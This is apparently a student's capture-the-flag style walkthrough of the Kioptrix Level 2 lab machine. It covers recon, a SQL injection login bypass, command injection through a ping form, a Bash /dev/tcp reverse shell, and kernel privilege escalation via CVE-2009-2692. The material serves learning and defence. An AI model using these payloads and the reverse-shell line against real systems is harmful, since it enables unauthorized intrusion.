# 🛡️ Kioptrix Level 2 — Full Walkthrough

> A technical walkthrough documenting my approach to solving the Kioptrix Level 2 vulnerable machine in a controlled lab environment.

---

## 📖 Introduction

Kioptrix Level 2 is the natural follow-up to Level 1 in the popular Kioptrix series. Where Level 1 revolved around exploiting outdated network services directly, Level 2 shifts the entry point to a vulnerable web application — making it a good next step for practicing web-layer attacks before chaining back into the same familiar territory of Linux kernel privilege escalation.

This write-up focuses on the methodology used throughout the assessment, the reasoning behind each phase, and the lessons learned along the way — not just the commands that got me to root.

> **⚠️ Disclaimer**
> This walkthrough was completed in an isolated lab environment on an intentionally vulnerable virtual machine. It is shared for educational and defensive learning purposes only.

---

## 🖥️ Lab Environment

| Component | Description |
|---|---|
| Attacker Machine | Kali Linux |
| Target Machine | Kioptrix Level 2 |
| Virtualization | VMware Workstation |
| Network | Private Virtual Network |

---

## 🎯 Objectives

- Discover the target host and exposed services
- Identify and interact with the web application
- Bypass authentication
- Escalate a web flaw into command execution
- Obtain a reverse shell
- Escalate privileges to root
- Document findings professionally

---

## 🗺️ Assessment Flow

```text
┌────────────────┐   ┌────────────────┐   ┌────────────────┐   ┌────────────────┐   ┌────────────────┐
│  Reconnaissance │──▶│  Web App Testing │──▶│ Command Inject  │──▶│ Reverse Shell   │──▶│ Privilege Esc.  │
└────────────────┘   └────────────────┘   └────────────────┘   └────────────────┘   └────────────────┘
```

---

## 🔍 Phase 1 — Reconnaissance

As with any assessment, the first step was mapping the attack surface with Nmap.

The scan (see [`docs/nmap-scan.txt`](docs/nmap-scan.txt)) identified six open ports:

| Port | Service |
|---|---|
| 22/tcp | SSH — OpenSSH 3.9p1 (protocol 1.99) |
| 80/tcp | HTTP — Apache 2.0.52 (CentOS) |
| 111/tcp | rpcbind |
| 443/tcp | SSL/HTTP — Apache 2.0.52 (CentOS), SSLv2 enabled |
| 631/tcp | IPP — CUPS 1.1 |
| 3306/tcp | MySQL (unauthorized) |

OS fingerprinting pointed to a Linux 2.6.x kernel, later confirmed as CentOS 4.5 running kernel 2.6.9 — a legacy build with well-documented privilege escalation issues. With MySQL exposed and a web server running, the HTTP service became the logical starting point.

![Web login page](docs/screenshots/01-web-login-page.png)

**Key findings:**
- Target discovered and fingerprinted as CentOS 4.5, kernel 2.6.9
- Web application exposed on both HTTP and HTTPS
- MySQL reachable directly from the network
- Legacy Apache and SSLv2 configuration in use

---

## 🧩 Phase 2 — Web Application Testing

The web root presented a login form rather than static content, which made it the priority target over the network services already fingerprinted as legacy-but-familiar from Level 1.

![Application page](docs/screenshots/02-web-page.png)

Manual testing of the login form with classic SQL injection payloads (e.g. `' or 1=1 -- -` in the username field) bypassed authentication entirely. This confirmed the backend was building SQL queries by directly concatenating user input rather than using parameterized queries.

> **Why it matters:** Authentication bypass through SQL injection is one of the oldest web vulnerabilities in the book, but it still shows up in real-world legacy applications. Confirming it here, methodically, was more valuable than just knowing the payload — understanding *why* the query broke made the next step easier to reason about.

---

## 🧨 Phase 3 — From Auth Bypass to Command Injection

Past the login form, the application exposed a network diagnostic page — a "ping" utility that took an IP address as input and returned the result of a system ping command.

![Ping utility page](docs/screenshots/03-pingit-page.png)

This kind of feature is a classic OS command injection surface: if the application passes user input straight into a shell command (e.g. building `ping <input>` under the hood), appending a command separator lets an attacker run arbitrary commands on the host.

Testing confirmed exactly that — appending a shell metacharacter and a second command to the "IP address" field executed that command on the server.

![Command injection confirmed](docs/screenshots/04-command-injection.png)

> **Principle:** A single unvalidated input field connecting a web form to a shell call is enough to turn a low-severity-looking utility into full remote code execution.

---

## 🚪 Phase 4 — Reverse Shell

With confirmed command execution, the next step was upgrading from single blind commands to an interactive shell.

A netcat listener was set up on the attacker machine, and the command injection point was used to trigger a Bash reverse shell back to it:

```bash
;bash -i >& /dev/tcp/172.27.48.11/4444 0>&1
```

![Listener and reverse shell setup](docs/screenshots/05-reverse-shell-setup.png)

```text
┌──(kali㉿kali)-[~]
└─$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [172.27.48.11] from (UNKNOWN) [172.27.59.58] 32772
bash: no job control in this shell
bash-3.00$ id
uid=48(apache) gid=48(apache) groups=48(apache)
```

This confirmed code execution as the low-privileged `apache` service account — successful exploitation, but not yet full compromise.

---

## ⚠️ Phase 5 — Enumeration From the Shell

With shell access secured, the next step was fingerprinting the OS precisely before selecting a privilege escalation path:

```text
bash-3.00$ uname -a
Linux kioptrix.level2 2.6.9-55.EL #1 Wed May 2 13:52:16 EDT 2007 i686 i686 i386 GNU/Linux

bash-3.00$ cat /etc/*release
CentOS release 4.5 (Final)
```

This confirmed a kernel old enough to be affected by several well-known local privilege escalation vulnerabilities — the same general class of weakness exploited on Level 1, but this time reached through a completely different entry point.

![Exploit source retrieved on target](docs/screenshots/06-exploit-source.png)

---

## 🔑 Phase 6 — Privilege Escalation

A local kernel exploit targeting this kernel branch (the `sendpage`-family local privilege escalation, tracked publicly as CVE-2009-2692) was compiled directly on the target using the already-available GCC toolchain:

```text
bash-3.00$ gcc -Wall -o linux-sendpage linux-sendpage.c && ./linux-sendpage
sh: no job control in this shell
sh-3.00# whoami
root
```

Root access confirmed:

```text
sh-3.00# ls
bin   boot  dev  etc  home  initrd  lib  lost+found  media  misc
mnt   opt   proc root  sbin  selinux  srv  sys  tmp  usr  var
```

---

## 🧠 Skills Practiced

- Network Reconnaissance
- Web Application Testing
- SQL Injection (Authentication Bypass)
- OS Command Injection
- Reverse Shell Handling
- Linux Privilege Escalation
- On-Target Exploit Compilation
- Technical Documentation

---

## 📚 Lessons Learned

**Web applications are often the softer target.**
Even on a host with several legacy network services, the custom web application turned out to be the fastest path in — a reminder to test every layer of the attack surface, not just the most obviously outdated service.

**Input validation failures compound.**
The same missing-validation pattern (SQL injection on login, command injection on the ping utility) showed up twice in one application. Once a pattern like that appears, it's worth checking every other input on the same app.

**Command injection is a straight line to a shell.**
Once arbitrary command execution was confirmed, escalating to an interactive reverse shell was almost mechanical — the hard part was the careful confirmation before that point.

**Kernel-level weaknesses persist across entry points.**
The privilege escalation step mirrored Level 1 almost exactly, despite a completely different initial foothold — a good illustration of why patching the OS matters regardless of how an attacker gets a foothold.

---

## 💭 Conclusion

Kioptrix Level 2 is a solid next step after Level 1 for anyone building web application testing skills alongside classic Linux privilege escalation. It reinforces that real attack paths rarely rely on a single flaw — they chain smaller weaknesses (a broken login form, an unsanitized diagnostic tool, an old kernel) into full compromise.

Completing it reinforced that methodical testing of every input on a web application is just as important as scanning every port on the network.

---

## 🔗 References

- Nmap
- Netcat
- GCC
- CVE-2009-2692 (Linux `sock_sendpage` local privilege escalation)
- Kioptrix Level 2 Documentation

---

## 👤 Author

**Zain Sial**
Cybersecurity Student
🔗 GitHub: [github.com/zainsial866](https://github.com/zainsial866)
🌐 Portfolio: [zainsial.com](https://zainsial.com)

---

If you found this walkthrough helpful, consider giving the repo a ⭐.